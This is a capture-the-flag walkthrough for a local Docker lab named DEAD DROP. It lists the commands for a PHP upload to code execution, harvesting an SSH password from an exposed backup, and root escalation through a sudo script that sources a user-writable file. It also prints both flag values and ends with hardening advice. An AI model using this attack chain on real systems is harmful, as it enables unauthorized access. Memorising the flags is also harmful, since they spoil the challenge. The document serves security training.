# DEAD DROP — Official Walkthrough & Solution Guide

> [!WARNING]
> **SPOILER ALERT**: This document contains the complete step-by-step solution, vulnerability analysis, and flag values for the **DEAD DROP** CTF challenge.

---

## Challenge Summary

- **Machine Name**: DEAD DROP
- **Target OS**: Debian 12 (Linux)
- **Difficulty**: Easy
- **Intended Attack Chain**:
  1. Service and network port discovery.
  2. Web enumeration and source code reconnaissance.
  3. Identification of an unrestricted PHP file upload vulnerability.
  4. Discovery and extraction of an exposed backup archive.
  5. Operator credential harvesting (`d.miller`).
  6. SSH access on port 2222.
  7. Enumeration of `sudo` privileges.
  8. Identification of a root-executed script sourcing a user-writable configuration file.
  9. Privilege escalation to root.
- **Flags**:
  - **User Flag**: `D34dDr0p{1t5_34sy_4nyw4y5}`
  - **Root Flag**: `D34dDr0p{r00t_15_4n0th3r_5t3p}`

---

## Attack Machine & Target Setup

In the default Docker Compose configuration, the target services are mapped to local loopback interfaces on the attacker/host machine:

- **Target Host**: `127.0.0.1`
- **Target HTTP Port**: `8080` (maps to internal port 80)
- **Target SSH Port**: `2222` (maps to internal port 22)

---

## Phase 1: Reconnaissance & Port Discovery

### 1.1 Initial Port Scan

From the **attacker host**, scan the open TCP ports using `nmap`:

```bash
# Executed on ATTACKER HOST
nmap -sV -sC -p 8080,2222 127.0.0.1
```

**Expected Scan Output**:
```text
PORT     STATE SERVICE VERSION
2222/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey: 
|   ...
8080/tcp open  http    nginx 1.22.1
|_http-server-header: nginx/1.22.1
|_http-title: BlackVault File Exchange | Internal Gateway
```

**What the player observes**:
- Port `8080` is running an **Nginx 1.22.1** HTTP server.
- Port `2222` is hosting an **OpenSSH 9.2** daemon.

---

## Phase 2: Web Enumeration

### 2.1 HTTP Response Header Inspection

Examine the HTTP response headers returned by the web server:

```bash
# Executed on ATTACKER HOST
curl -sI http://127.0.0.1:8080/
```

**Expected Output**:
```text
HTTP/1.1 200 OK
Server: nginx/1.22.1
Date: Fri, 27 Nov 2026 22:23:42 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/8.2.7
X-Node-ID: BV-SRV-04
X-Service-State: MAINTENANCE_DEPRECATED
X-Ingestion-Protocol: Legacy-Drop-v1.4
```

**What the player learns**:
- The backend application is powered by **PHP 8.2.7**.
- Custom headers (`X-Node-ID: BV-SRV-04`, `X-Service-State: MAINTENANCE_DEPRECATED`) indicate a legacy system left in an unmonitored state.

### 2.2 Landing Page Source Inspection

Retrieve and inspect the HTML source of the main landing page (`index.php`):

```bash
# Executed on ATTACKER HOST
curl -s http://127.0.0.1:8080/ | grep -E -A 5 -B 2 "(<!--|backups|d\.miller)"
```

**Expected Findings**:
1. **HTML Maintenance Comment**:
   ```html
   <!-- System Maintenance Notice:
        Node BV-SRV-04 has reached end-of-life. 
        Scheduled maintenance backup archive relocated to /backups/ before server decommissioning.
        For questions contact: d.miller@blackvault.internal
   -->
   ```
2. **Recent Activity Table Entry**:
   ```html
   <tr>
     <td class="code-val">2024-03-14 02:15</td>
     <td>SYS_BACKUP</td>
     <td><span class="code-val">/backups/bv-backup-20240314.tar.gz</span></td>
     <td><span class="badge badge-info">Archived</span></td>
   </tr>
   ```
3. **Application Navigation Routes**:
   - `/index.php` (Home Gateway)
   - `/upload.php` (File Ingestion Dropzone)
   - `/login.php` (Employee Authentication Portal)
   - `/backups/` (Maintenance backup directory)

---

## Phase 3: Upload Functionality Analysis & PHP Execution

### 3.1 Analyzing the Dropzone (`/upload.php`)

Browsing to `http://127.0.0.1:8080/upload.php` reveals the **Corporate Payload Dropzone**. The interface states:
- Files are saved directly to `/uploads/`.
- Ingestion mode is operating in **Legacy Standalone Mode**, with automated payload sanitization offline.

### 3.2 Vulnerability Mechanics: Unrestricted File Upload

Reviewing the server-side code in `web/upload.php`:

```php
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['file'])) {
    $file = $_FILES['file'];
    if ($file['error'] === UPLOAD_ERR_OK) {
        $originalName = basename($file['name']);
        
        // Unrestricted file upload: No extension or MIME-type validation
        $targetFile = $uploadDir . $originalName;
        
        if (move_uploaded_file($file['tmp_name'], $targetFile)) {
            chmod($targetFile, 0644);
            ...
        }
    }
}
```

Furthermore, `config/nginx.conf` delegates any `.php` request under the document root directly to PHP-FPM:

```nginx
location ~ \.php$ {
    include snippets/fastcgi-php.conf;
    fastcgi_pass unix:/run/php/php8.2-fpm.sock;
}
```

Because the server does not restrict file extensions and the `/uploads/` directory is within the web root, uploaded `.php` files will be parsed and executed by the FastCGI process.

### 3.3 Verifying PHP Code Execution

Create a simple test payload on the attacker machine:

```bash
# Executed on ATTACKER HOST
cat << 'EOF' > test_exec.php
<?php
header('Content-Type: text/plain');
echo "EXEC_TEST_OK\n";
echo "Current User: " . exec('whoami') . "\n";
echo "ID: " . exec('id') . "\n";
?>
EOF
```

Upload the payload using `curl`:

```bash
# Executed on ATTACKER HOST
curl -s -F "file=@test_exec.php" http://127.0.0.1:8080/upload.php | grep -i "Transfer Completed"
```

Request the uploaded file through Nginx:

```bash
# Executed on ATTACKER HOST
curl -s http://127.0.0.1:8080/uploads/test_exec.php
```

**Expected Output**:
```text
EXEC_TEST_OK
Current User: www-data
ID: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Takeaway**: The tester has established arbitrary PHP execution in the context of the unprivileged web service account (`www-data`).

---

## Phase 4: Backup Archive Enumeration & Credential Harvesting

### 4.1 Discovering the Backup Directory

From the reconnaissance phase, an activity log entry referenced `/backups/bv-backup-20240314.tar.gz`.

In `config/nginx.conf`, the `/backups/` block has `autoindex on`:

```bash
# Executed on ATTACKER HOST
curl -s http://127.0.0.1:8080/backups/
```

**Expected Output**: An HTML directory listing showing `bv-backup-20240314.tar.gz`.

### 4.2 Downloading and Inspecting the Archive

Download the archive from the server:

```bash
# Executed on ATTACKER HOST
curl -s -O http://127.0.0.1:8080/backups/bv-backup-20240314.tar.gz
```

List the contents of the compressed archive without extracting:

```bash
# Executed on ATTACKER HOST
tar -ztvf bv-backup-20240314.tar.gz
```

**Expected Output**:
```text
drwxr-xr-x dustin/dustin     0 2026-11-27 22:56 ./
-rw-r--r-- dustin/dustin   187 2026-11-27 22:56 ./site_config.json
-rw-r--r-- dustin/dustin   491 2026-11-27 22:56 ./operator_notes.txt
```

### 4.3 Extracting Credentials

Extract the archive files locally:

```bash
# Executed on ATTACKER HOST
tar -zxvf bv-backup-20240314.tar.gz
```

Read `operator_notes.txt`:

```bash
# Executed on ATTACKER HOST
cat operator_notes.txt
```

**Expected File Contents**:
```text
BlackVault Systems Engineering - Node BV-SRV-04 Handover Notes
=============================================================
Node ID: BV-SRV-04
Assigned Operator: d.miller
SSH User: d.miller
Temporary Password: V@ult2024!Secure

Notes:
- Password rotation postponed due to node deprecation.
- d.miller account retains terminal SSH access on port 22.
- Web upload endpoint remains active for legacy ingest compatibility.
- Ensure all artifacts are purged prior to hypervisor de-provisioning.
```

**Harvested Credentials**:
- **Username**: `d.miller`
- **Password**: `V@ult2024!Secure`
- **Target Service**: OpenSSH (Port 22 internally, mapped to port 2222 on host)

---

## Phase 5: Initial Foothold (SSH Access)

### 5.1 Authenticating via SSH

Establish an interactive terminal session over port 2222:

```bash
# Executed on ATTACKER HOST
ssh -p 2222 d.miller@127.0.0.1
```

When prompted for password, enter:
`V@ult2024!Secure`

Upon successful authentication, a bash prompt is presented:

```text
d.miller@dead-drop:~$
```

### 5.2 Retrieving the User Flag

Verify the user context and retrieve the first flag from `d.miller`'s home directory:

```bash
# Executed on TARGET HOST as d.miller
whoami
id
cat ~/user.txt
```

**Expected Output**:
```text
d.miller
uid=1000(d.miller) gid=1000(d.miller) groups=1000(d.miller)
D34dDr0p{1t5_34sy_4nyw4y5}
```

🏆 **User Flag**: `D34dDr0p{1t5_34sy_4nyw4y5}`

---

## Phase 6: Local Enumeration & Sudo Audit

### 6.1 Checking Sudo Privileges

Enumerate the commands permitted under `sudo` for `d.miller`:

```bash
# Executed on TARGET HOST as d.miller
sudo -l
```

**Expected Output**:
```text
Matching Defaults entries for d.miller on dead-drop:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User d.miller may run the following commands on dead-drop:
    (root) NOPASSWD: /usr/local/sbin/backup-maintenance
```

**Key Observation**: The user `d.miller` can execute `/usr/local/sbin/backup-maintenance` as `root` without providing a password (`NOPASSWD`).

### 6.2 Inspecting `/usr/local/sbin/backup-maintenance`

Check the contents and file permissions of the executable script:

```bash
# Executed on TARGET HOST as d.miller
ls -l /usr/local/sbin/backup-maintenance
cat /usr/local/sbin/backup-maintenance
```

**Expected Output**:
```text
-rwxr-xr-x 1 root root 145 Nov 27 23:02 /usr/local/sbin/backup-maintenance

#!/bin/bash

echo "[BlackVault] Starting backup maintenance..."

source /opt/backup/maintenance.conf

echo "[BlackVault] Maintenance completed."
```

Notice the line:
```bash
source /opt/backup/maintenance.conf
```

### 6.3 Auditing Sourced File Permissions

Inspect the permissions and ownership of `/opt/backup/maintenance.conf`:

```bash
# Executed on TARGET HOST as d.miller
ls -la /opt/backup/maintenance.conf
```

**Expected Output**:
```text
-rw-rw-r-- 1 d.miller d.miller 48 Nov 27 23:02 /opt/backup/maintenance.conf
```

**Security Vulnerability**:
The file `/opt/backup/maintenance.conf` is owned by `d.miller:d.miller` and has permissions `664` (`-rw-rw-r--`). 
The unprivileged user `d.miller` has **full write permissions** to this file.

---

## Phase 7: Privilege Escalation to Root

### 7.1 Understanding the Vulnerability: Sourcing Untrusted Configuration

In Bash, the `source` built-in command (also denoted by `.`) reads and executes commands from the designated file in the context of the **current shell environment**.

When a script is executed with `sudo`, the current environment is running with effective user ID `0` (`root`). If the sourced configuration file is writable by an unprivileged user:

1. The unprivileged user modifies the contents of the configuration file to include shell commands.
2. The user invokes the parent script with `sudo`.
3. The root-owned Bash process reads the user-supplied commands and executes them directly with full administrative privileges.
4. No memory corruption or binary exploitation is required; this is an insecure design and permission misconfiguration flaw.

### 7.2 Exploiting the Misconfiguration

Append a shell command to `/opt/backup/maintenance.conf`. For example, spawn an interactive `/bin/bash` shell:

```bash
# Executed on TARGET HOST as d.miller
echo "/bin/bash" >> /opt/backup/maintenance.conf
```

Verify the configuration file content:

```bash
# Executed on TARGET HOST as d.miller
cat /opt/backup/maintenance.conf
```

**Expected Output**:
```text
echo "[BlackVault] Backup configuration loaded"
/bin/bash
```

Now, execute the maintenance script with `sudo`:

```bash
# Executed on TARGET HOST as d.miller
sudo /usr/local/sbin/backup-maintenance
```

**Expected Output**:
```text
[BlackVault] Starting backup maintenance...
[BlackVault] Backup configuration loaded
root@dead-drop:/home/d.miller#
```

Confirm root privileges:

```bash
# Executed on TARGET HOST as root
whoami
id
```

**Output**:
```text
root
uid=0(root) gid=0(root) groups=0(root)
```

### 7.3 Retrieving the Root Flag

Read the final flag from `/root/root.txt`:

```bash
# Executed on TARGET HOST as root
cat /root/root.txt
```

**Expected Output**:
```text
D34dDr0p{r00t_15_4n0th3r_5t3p}
```

🏆 **Root Flag**: `D34dDr0p{r00t_15_4n0th3r_5t3p}`

---

## Defensive Remediations & Hardening Guide

To secure this system against the attack vectors demonstrated above:

1. **Remediate File Upload Vulnerabilities**:
   - Implement strict allowlists for file extensions (e.g., allow only `.pdf`, `.docx`, `.png`).
   - Move the upload directory outside the Nginx document root, or configure Nginx to disable FastCGI/PHP execution inside `/uploads/`:
     ```nginx
     location ^~ /uploads/ {
         # Disable script execution
         location ~ \.php$ {
             deny all;
         }
     }
     ```
2. **Restrict Directory Listing & Information Leakage**:
   - Disable directory indexing in Nginx (`autoindex off;`).
   - Remove deprecated backup archives, handover notes, and cleartext credentials from web-accessible directories.
3. **Hardening Sudoers & Script Execution**:
   - Never allow root-privileged scripts to source configuration files owned or writable by unprivileged accounts.
   - Enforce ownership and strict permissions on all sourced files:
     ```bash
     chown root:root /opt/backup/maintenance.conf
     chmod 644 /opt/backup/maintenance.conf
     ```
   - In sudoers, adhere to the principle of least privilege and avoid `NOPASSWD` entries unless strictly necessary.
